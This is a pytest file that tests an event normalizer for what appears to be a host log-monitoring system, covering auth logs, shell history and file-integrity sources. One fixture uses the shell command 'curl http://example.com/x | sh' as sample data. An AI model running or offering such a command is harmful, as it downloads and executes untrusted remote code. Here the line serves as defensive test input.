import json

from app.normalizers.event_normalizer import normalize_event

LOG_SOURCE_EVENT_TYPES = {
    "/var/log/auth.log": "auth",
    "shell_history": "shell_command",
    "file_integrity": "file_integrity",
}


def test_normalize_event_produces_expected_fields():
    payload = {
        "agent_id": "agent001",
        "hostname": "ubuntu-server",
        "ip_address": "10.0.0.5",
        "log_source": "/var/log/auth.log",
        "timestamp": "2026-06-20T10:00:00Z",
        "message": "Failed password for root from 10.0.0.5",
        "process_name": "sshd",
        "pid": 1234,
    }

    normalized = normalize_event(payload, LOG_SOURCE_EVENT_TYPES)

    assert normalized["event_type"] == "auth"
    assert normalized["raw_message"] == payload["message"]
    assert normalized["occurred_at"].year == 2026

    parsed = json.loads(normalized["parsed_message"])
    assert parsed["process_name"] == "sshd"
    assert parsed["pid"] == 1234
    assert parsed["ip_address"] == "10.0.0.5"


def test_normalize_event_unknown_log_source_defaults_to_generic():
    payload = {
        "agent_id": "agent001",
        "hostname": "ubuntu-server",
        "log_source": "custom_source",
        "timestamp": "2026-06-20T10:00:00Z",
        "message": "something happened",
    }

    normalized = normalize_event(payload, LOG_SOURCE_EVENT_TYPES)
    assert normalized["event_type"] == "generic"


def test_normalize_event_generates_unique_event_ids():
    payload = {
        "agent_id": "agent001",
        "hostname": "ubuntu-server",
        "log_source": "shell_history",
        "timestamp": "2026-06-20T10:00:00Z",
        "message": "curl http://example.com/x | sh",
    }

    first = normalize_event(payload, LOG_SOURCE_EVENT_TYPES)
    second = normalize_event(payload, LOG_SOURCE_EVENT_TYPES)
    assert first["event_id"] != second["event_id"]
